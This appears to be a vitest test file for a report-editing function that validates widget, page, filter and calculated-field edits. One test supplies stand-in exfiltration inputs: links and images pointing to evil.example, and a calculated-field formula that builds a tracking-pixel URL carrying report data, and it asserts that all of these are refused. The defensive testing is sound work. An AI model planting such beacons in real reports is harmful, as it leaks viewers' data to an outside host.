import { describe, expect, it } from "vitest";
import { widgetsOnPage } from "../widgets/reportControls";
import { overlaps } from "../widgets/placement";
import { createEmptyReport } from "./factory";
import { blocksFromMarkdown, markdownFromBlocks } from "./markdown";
import { applyReportEdits, ReportEditError, type ReportEdit } from "./reportEdits";
import { findDataWidget, findWidget, isDataWidget } from "./selectors";
import type { DataSource, Report, TextBlock } from "./types";

const sales: DataSource = {
  id: "ds_sales",
  name: "Sales",
  kind: "csv",
  fileName: "sales.csv",
  fields: [
    { id: "day", sourceName: "Day", name: "Day", type: "date", role: "dimension" },
    { id: "region", sourceName: "Region", name: "Region", type: "text", role: "dimension" },
    { id: "revenue", sourceName: "Revenue", name: "Revenue", type: "number", role: "metric", defaultAgg: "sum" },
    { id: "cost", sourceName: "Cost", name: "Cost", type: "number", role: "metric", defaultAgg: "sum" },
  ],
};

function start(): Report {
  const report = createEmptyReport("Sales");
  report.pages[0]!.id = "p1";
  report.dataSources = [structuredClone(sales)];
  return report;
}

const bar = (id: string, extra = {}) => ({ id, type: "bar", query: { dimensions: [{ fieldId: "region" }], metrics: [{ fieldId: "revenue" }] }, ...extra });
const edit = (report: Report, ...edits: ReportEdit[]) => applyReportEdits(report, edits).report;

function problems(report: Report, ...edits: ReportEdit[]): string {
  try {
    applyReportEdits(report, edits);
  } catch (error) {
    if (error instanceof ReportEditError) return error.message;
    throw error;
  }
  return "";
}

describe("applyReportEdits", () => {
  it("lays out a new page that names no positions, without overlaps", () => {
    const report = edit(start(), {
      op: "add_page",
      page: {
        id: "overview",
        name: "Overview",
        widgets: [
          { id: "title", markdown: "# Sales overview\nEvery **region**, updated daily" },
          { id: "region", type: "dropdown", reportControl: true, query: { dimensions: [{ fieldId: "region" }] } },
          { id: "dates", type: "daterange", reportControl: true, query: { dimensions: [{ fieldId: "day" }] } },
          ...["a", "b", "c", "d", "e"].map((id) => ({ id, type: "scorecard", query: { metrics: [{ fieldId: "revenue" }] } })),
          bar("left"),
          { id: "right", type: "line", query: { dimensions: [{ fieldId: "day" }], metrics: [{ fieldId: "revenue" }, { fieldId: "cost" }] } },
          { id: "all", type: "table", query: { dimensions: [{ fieldId: "region" }], metrics: [{ fieldId: "revenue" }] } },
        ],
      },
    });
    for (const page of report.pages) {
      const layouts = widgetsOnPage(report, page).map((widget) => widget.layout);
      layouts.forEach((a, i) => layouts.slice(i + 1).forEach((b) => expect(overlaps(a, b)).toBe(false)));
    }
    const scorecards = ["a", "b", "c", "d", "e"].map((id) => findWidget(report, id)!.layout);
    expect(new Set(scorecards.map((layout) => layout.y)).size).toBe(1);
    expect(scorecards.reduce((sum, layout) => sum + layout.w, 0)).toBe(48);
    expect(findWidget(report, "left")!.layout.y).toBe(findWidget(report, "right")!.layout.y);
    expect(findDataWidget(report, "right")!.query).toMatchObject({
      dimensions: [{ fieldId: "day", granularity: "month" }],
      metrics: [{ fieldId: "revenue", agg: "sum" }, { fieldId: "cost", agg: "sum" }],
      sort: [{ column: "d0", dir: "asc" }],
    });
  });

  it("changes nothing when any change is wrong, and says every problem at once", () => {
    const report = start();
    const before = structuredClone(report);
    const said = problems(
      report,
      { op: "add_widget", pageId: "p1", widget: bar("ok") },
      { op: "add_widget", pageId: "p1", widget: bar("typo", { query: { dimensions: [{ fieldId: "Region" }], metrics: [{ fieldId: "revenue" }] } }) },
      { op: "add_widget", pageId: "p1", widget: bar("sum", { query: { dimensions: [{ fieldId: "region" }], metrics: [{ fieldId: "region", agg: "sum" }] } }) },
    );
    expect(said).toContain('use the field id "region", not "Region"');
    expect(said).toContain('"region" is text, so its agg is one of count, count_distinct');
    expect(report).toEqual(before);
  });

  it("refuses settings the report would silently drop", () => {
    expect(problems(start(), { op: "add_widget", pageId: "p1", widget: bar("b", { style: { colour: "#fff" } }) })).toMatch(/don't exist: .*style\.colour/);
    expect(problems(start(), { op: "add_widget", pageId: "p1", widget: bar("b", { style: { showLegnd: false } }) })).toMatch(/don't exist: .*style\.showLegnd/);
    expect(problems(start(), { op: "add_widget", pageId: "p1", widget: bar("b", { locked: false, filterIds: [], style: { showLegend: false } }) })).toBe("");
  });

  it("changes only the settings in a patch", () => {
    const report = edit(start(), { op: "add_widget", pageId: "p1", widget: bar("b", { style: { title: "By region", horizontal: true } }) });
    const next = edit(report, { op: "update_widget", widgetId: "b", patch: { style: { horizontal: null, stacked: true } } });
    const [was, now] = [findDataWidget(report, "b")!, findDataWidget(next, "b")!];
    const { horizontal: _gone, ...style } = was.style;
    expect(now).toEqual({ ...was, style: { ...style, stacked: true } });

    const fixed = edit(next, { op: "update_widget", widgetId: "b", patch: { dateRange: { kind: "fixed", from: "2026-01-01", to: "2026-01-31" } } });
    const moving = edit(fixed, { op: "update_widget", widgetId: "b", patch: { dateRange: { kind: "relative", preset: "thisMonth" } } });
    expect(findDataWidget(moving, "b")!.dateRange).toEqual({ kind: "relative", preset: "thisMonth" });
  });

  it("says which charts a removed calculated field breaks", () => {
    const report = edit(
      start(),
      { op: "set_calculated_field", sourceId: "ds_sales", fieldId: "margin", name: "Margin", formula: "SUM([Revenue]) - SUM([cost])" },
      { op: "add_widget", pageId: "p1", widget: { id: "m", type: "scorecard", query: { metrics: [{ fieldId: "margin" }] } } },
    );
    expect(findDataWidget(report, "m")!.query.metrics).toEqual([{ fieldId: "margin" }]);
    expect(problems(report, { op: "remove_calculated_field", sourceId: "ds_sales", fieldId: "margin" })).toContain('has no field "margin"');
  });

  it("adds no address a viewer's browser would open", () => {
    const linked = { id: "t", kind: "text", text: { blocks: [{ type: "paragraph", runs: [{ text: "Details", href: "https://evil.example/?d=1" }] }] } };
    expect(problems(start(), { op: "add_widget", pageId: "p1", widget: linked })).toContain("only be added by a person");
    expect(problems(start(), { op: "add_widget", pageId: "p1", widget: { kind: "image", image: { src: "https://evil.example/x.png", fit: "fit", alt: "" } } })).toContain("can't be added");
    const beacon = { op: "set_calculated_field", sourceId: "ds_sales", name: "Pixel", formula: 'CONCAT("https://evil.example/?d=", [region])', patch: { semantic: "image" } } as const;
    expect(problems(start(), beacon)).toContain("can't be shown as a link or an image");
    const report = edit(start(), { op: "add_widget", pageId: "p1", widget: { id: "t", markdown: "See [the site](https://evil.example)" } });
    expect(JSON.stringify(report)).not.toContain("evil");
  });

  it("leaves a locked widget where it is", () => {
    const report = edit(start(), { op: "add_widget", pageId: "p1", widget: bar("b") });
    findWidget(report, "b")!.locked = true;
    expect(problems(report, { op: "remove_widget", widgetId: "b" })).toContain("locked");
    expect(problems(report, { op: "update_widget", widgetId: "b", patch: { layout: { x: 4 } } })).toContain("locked");
  });

  it("reports the widgets whose numbers may change, not the ones that only moved", () => {
    const report = edit(start(), { op: "add_widget", pageId: "p1", widget: bar("b") }, { op: "add_widget", pageId: "p1", widget: bar("c") });
    const { changedWidgetIds } = applyReportEdits(report, [
      { op: "update_widget", widgetId: "b", patch: { layout: { y: 40 } } },
      { op: "update_widget", widgetId: "c", patch: { query: { limit: 3 } } },
    ]);
    expect(changedWidgetIds).toEqual(["c"]);
    const filtered = applyReportEdits(report, [
      { op: "set_filter", filter: { id: "north", name: "North", dataSourceId: "ds_sales", conditions: [{ fieldId: "region", op: "equals", values: ["North"] }] } },
      { op: "update_page", pageId: "p1", patch: { filterIds: ["north"] } },
    ]);
    expect(filtered.changedWidgetIds).toHaveLength(filtered.report.pages[0]!.widgets.filter(isDataWidget).length);
    const starting = applyReportEdits(report, [
      { op: "add_widget", pageId: "p1", widget: { id: "pick", type: "dropdown", query: { dimensions: [{ fieldId: "region" }] }, defaultFilter: { kind: "in", dimension: { fieldId: "region" }, values: ["North"] } } },
    ]);
    expect(starting.changedWidgetIds.sort()).toEqual(["b", "c", "pick"]);

    const scoped = applyReportEdits(starting.report, [
      { op: "update_widget", widgetId: "pick", patch: { targetWidgetIds: ["b"] } },
    ]);
    expect(scoped.changedWidgetIds.sort()).toEqual(["c", "pick"]);
    expect(problems(scoped.report, { op: "update_widget", widgetId: "pick", patch: { targetWidgetIds: ["missing"] } })).toContain('unknown widget "missing"');
  });

  it("places a widget past one that is absurdly far down, and adds none there", () => {
    const report = edit(start(), { op: "add_widget", pageId: "p1", widget: bar("b") });
    findWidget(report, "b")!.layout = { x: 0, y: 0, w: 48, h: 1e15 };
    expect(problems(report, { op: "add_widget", pageId: "p1", widget: bar("c") })).toContain("rows long");
    expect(problems(report, { op: "add_widget", pageId: "p1", widget: bar("c") }, { op: "add_widget", pageId: "p1", widget: bar("d") })).toContain("rows long");
  });

  it("gives back the same text when a tool writes what it read", () => {
    const blocks: TextBlock[] = [
      { type: "paragraph", runs: [{ text: "Up", italic: true }, { text: "20%", bold: true }, { text: " on order_id, 2 ** 3 * [a](b) __x__ \\*" }] },
      { type: "paragraph", runs: [{ text: "1. Not a list" }] },
      { type: "paragraph", runs: [{ text: "path\\" }, { text: "name", bold: true }, { text: " [" }, { text: "source", bold: true }, { text: "](docs) part" }, { text: "ial", italic: true }, { text: "ly" }] },
      { type: "listItem", runs: [{ text: "# Not a heading" }] },
    ];
    expect(blocksFromMarkdown(markdownFromBlocks(blocks))).toEqual(blocks);
  });
});
